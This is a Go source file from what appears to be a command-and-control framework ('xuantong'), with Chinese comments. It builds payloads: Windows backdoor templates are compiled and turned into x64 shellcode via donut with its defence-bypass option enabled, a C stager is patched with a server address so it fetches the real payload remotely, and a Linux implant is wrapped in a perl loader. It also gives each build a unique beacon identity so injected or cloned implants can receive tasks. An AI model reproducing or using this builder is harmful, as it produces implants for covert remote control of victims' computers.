package builder

import (
	"bytes"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/Binject/go-donut/donut"

	"xuantong/sdk/routes"
	"xuantong/sdk/util"
)

// Shellcode 是一次 shellcode/加载器生成的产物。
type Shellcode struct {
	Filename string // 下载时展示的文件名
	Data     []byte // 文本产物（hex 串或 perl 脚本）
	// PayloadSalt 是这份产物的载荷标识（hex 32 字符）：产物做控制面 v2 握手时
	// 用它派生载荷证明，监听器据此确认客户端是自己发出去的这份载荷。
	// stager 不做 v2 握手，恒为空。
	PayloadSalt string
}

// ShellcodeWindows 编译 Windows 后门模板并转成 x64 shellcode（hex 文本）。
func (b *Builder) ShellcodeWindows() (*Shellcode, error) {
	if err := b.checkProfile(); err != nil {
		return nil, err
	}
	if err := b.checkDataPlane(); err != nil {
		return nil, err
	}
	winTpl, err := b.templateDir("ShellCode", "Windows")
	if err != nil {
		return nil, err
	}
	tempDir, err := b.prepareTemplate(winTpl)
	if err != nil {
		return nil, err
	}
	defer os.RemoveAll(tempDir)

	// 本次构建独立的后门标识盐：注入/克隆出的实例要能与在跑的后门区分身份，
	// 否则 beacon_id 相同，监听器不会把注入实例提升为主机。
	salt, err := b.writeShellcodeConf(tempDir, profileImportPath("windows"))
	if err != nil {
		return nil, err
	}
	base := strconv.Itoa(int(time.Now().UnixNano()))
	exe := absPath(filepath.Join(b.WorkDir, base+".exe"))
	if out, err := b.runEnv(tempDir, b.targetEnv("windows", "amd64", "0"),
		b.GoBin, "build", "-ldflags", "-s -w", "-mod=vendor", "-o", exe); err != nil {
		return nil, fmt.Errorf("编译错误：%v %s", err, out)
	}
	defer os.Remove(exe)

	hexStr := donutShellcode(exe)
	if hexStr == "" {
		return nil, fmt.Errorf("shellcode 生成失败")
	}
	return &Shellcode{Filename: "shellcode.hex", Data: []byte(hexStr), PayloadSalt: salt}, nil
}

// ShellcodeStager 用 C stager（无指令期先拉取真正的 shellcode）编译出 x64 shellcode。
// stager 只做一件事：到文件节点数据面的 RAPI[5] 分段路由拉取真正的载荷，
// 所以内嵌的地址是**文件 worker 的数据面地址**，不是端点自己的回连地址。
// 文件节点没有固定路径的免凭据下载入口，拉不到就没有别的通道可退。
func (b *Builder) ShellcodeStager() (*Shellcode, error) {
	if err := b.checkDataPlane(); err != nil {
		return nil, err
	}
	if err := os.MkdirAll(b.WorkDir, 0755); err != nil {
		return nil, err
	}
	base := strconv.Itoa(int(time.Now().UnixNano()))
	tempDir := filepath.Join(b.WorkDir, base)
	if err := os.MkdirAll(tempDir, 0755); err != nil {
		return nil, err
	}
	defer os.RemoveAll(tempDir)

	// 把占位符替换成文件 worker 的数据面地址与 RAPI[5] 分段路由。
	code, err := b.stagerSource()
	if err != nil {
		return nil, err
	}
	cFile := filepath.Join(tempDir, "shellcode.c")
	if err := os.WriteFile(cFile, []byte(code), 0644); err != nil {
		return nil, err
	}

	exe := absPath(filepath.Join(b.WorkDir, base+".exe"))
	if out, err := b.run(b.MingwGCC, "-o", exe, cFile, "-lws2_32"); err != nil {
		return nil, fmt.Errorf("编译 stager 错误：%v %s", err, out)
	}
	// 去除符号，失败不致命
	_, _ = b.run(b.MingwStrip, exe)
	defer os.Remove(exe)

	hexStr := donutShellcode(exe)
	if hexStr == "" {
		return nil, fmt.Errorf("shellcode 生成失败")
	}
	return &Shellcode{Filename: "shellcode.hex", Data: []byte(hexStr)}, nil
}

// stagerSource 读取 C stager 源码并把数据面地址、端口与 RAPI[5] 路由写入占位符。
// 路由不足时返回可读错误，避免产出会访问错误路径的加载器。
func (b *Builder) stagerSource() (string, error) {
	if len(b.Data) <= routes.IdxStage {
		return "", fmt.Errorf("数据面路由不足 %d 条（当前 %d 条），无法写入 stage 分段路由", routes.DataCount, len(b.Data))
	}
	src, err := b.templateDir("ShellCode", "C", "shellcode.c")
	if err != nil {
		return "", err
	}
	raw, err := os.ReadFile(src)
	if err != nil {
		return "", fmt.Errorf("读取 stager 源码失败：%w", err)
	}
	code := strings.ReplaceAll(string(raw), "PORTSTRING", b.ResourcePort)
	code = strings.ReplaceAll(code, "IPSTRING", b.ResourceServer)
	code = strings.ReplaceAll(code, "ROUTESTRING", "/api/v1"+b.Data[routes.IdxStage])
	return code, nil
}

// ShellcodeLinux 编译 Linux 加载器并打包成 perl 文本。
func (b *Builder) ShellcodeLinux() (*Shellcode, error) {
	if err := b.checkProfile(); err != nil {
		return nil, err
	}
	if err := b.checkDataPlane(); err != nil {
		return nil, err
	}
	linTpl, err := b.templateDir("ShellCode", "Linux")
	if err != nil {
		return nil, err
	}
	tempDir, err := b.prepareTemplate(linTpl)
	if err != nil {
		return nil, err
	}
	defer os.RemoveAll(tempDir)

	salt, err := b.writeConf(tempDir, "config/conf.go", profileImportPath("linux"), b.BeaconSalt)
	if err != nil {
		return nil, err
	}
	if out, err := b.runEnv(tempDir, b.targetEnv("linux", "amd64", "0"),
		b.GoBin, "build", "-ldflags", "-s -w", "-buildvcs=false", "-mod=vendor", "-o", "shellcode"); err != nil {
		return nil, fmt.Errorf("编译错误：%v %s", err, out)
	}
	if out, err := b.runEnv(tempDir, nil, "bash", "./build.sh"); err != nil {
		return nil, fmt.Errorf("创建 perl 加载器错误：%v %s", err, out)
	}
	contents, err := os.ReadFile(filepath.Join(tempDir, "shellcode.pl"))
	if err != nil {
		return nil, fmt.Errorf("读取 shellcode.pl 失败：%w", err)
	}
	return &Shellcode{Filename: "shellcode.pl", Data: contents, PayloadSalt: salt}, nil
}

// writeShellcodeConf 给本次构建写后门配置：用构建级独立 BeaconSalt，
// 不复用监听器级的盐。返回本次构建的载荷标识。
func (b *Builder) writeShellcodeConf(tempDir, profileImport string) (string, error) {
	beaconSalt, err := buildBeaconSalt()
	if err != nil {
		return "", err
	}
	return b.writeConf(tempDir, "config/conf.go", profileImport, beaconSalt)
}

// buildBeaconSalt 生成本次构建独立的后门标识盐（16 字节随机，32 hex）。
//
// 监听器级 BeaconSalt 决定宿主机的 beacon_id，被注入或克隆出的实例若沿用同一个盐，
// 算出的 beacon_id 与在跑的后门相同：监听器不会把它提升为主机，实例拿不到任务。
// 构建级独立盐让每份 windows 产物有各自的实例身份。
func buildBeaconSalt() (string, error) {
	buf := make([]byte, 16)
	if _, err := rand.Read(buf); err != nil {
		return "", fmt.Errorf("生成后门标识盐失败：%w", err)
	}
	return hex.EncodeToString(buf), nil
}

// prepareTemplate 把模板目录拷到编译临时目录。
func (b *Builder) prepareTemplate(srcDir string) (string, error) {
	if _, err := os.Stat(srcDir); err != nil {
		return "", fmt.Errorf("模板不存在：%s", srcDir)
	}
	if err := os.MkdirAll(b.WorkDir, 0755); err != nil {
		return "", err
	}
	tempDir := filepath.Join(b.WorkDir, strconv.Itoa(int(time.Now().UnixNano())))
	if err := util.CopyDir(srcDir, tempDir); err != nil {
		return "", fmt.Errorf("创建临时目录失败：%w", err)
	}
	return tempDir, nil
}

// writeConf 把当前编译配置写进模板的配置文件。
// shellcode 模板走 WebSocket 数据面（HTTP 兜底通道由 stager 单独编译）。
// beaconSalt 为空时用构建器的监听器级盐。
// 返回本次编译的载荷标识（hex 32 字符）。
func (b *Builder) writeConf(tempDir, rel, profileImport, beaconSalt string) (string, error) {
	salt, key, err := b.payloadMaterial()
	if err != nil {
		return "", err
	}
	if beaconSalt == "" {
		beaconSalt = b.BeaconSalt
	}
	path := filepath.Join(tempDir, rel)
	if err := os.WriteFile(path, []byte(b.genConfigHTTP("", "", profileImport, beaconSalt, salt, key)), 0644); err != nil {
		return "", fmt.Errorf("写入配置数据错误：%w", err)
	}
	return salt, nil
}

// targetEnv 组装交叉编译环境变量。
// 必须带上宿主环境：go build 依赖 HOME/GOCACHE/PATH，只给三个变量会因找不到
// 构建缓存目录而失败。
func (b *Builder) targetEnv(goos, goarch, cgo string) []string {
	return append([]string{"GOOS=" + goos, "GOARCH=" + goarch, "CGO_ENABLED=" + cgo}, os.Environ()...)
}

// absPath 把相对路径转成绝对路径（编译命令的工作目录与产物目录不同）。
func absPath(p string) string {
	abs, err := filepath.Abs(p)
	if err != nil {
		return p
	}
	return abs
}

// donutShellcode 把 exe 转成 hex 形式的 x64 shellcode。
func donutShellcode(path string) string {
	raw, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	sc, err := donut.ShellcodeFromBytes(bytes.NewBuffer(raw), &donut.DonutConfig{
		Arch:     donut.X64,
		Type:     donut.DONUT_MODULE_EXE,
		InstType: donut.DONUT_INSTANCE_PIC,
		Entropy:  donut.DONUT_ENTROPY_DEFAULT,
		Compress: 1,
		Format:   uint32(1),
		Bypass:   3,
	})
	if err != nil {
		return ""
	}
	return hex.EncodeToString(sc.Bytes())
}
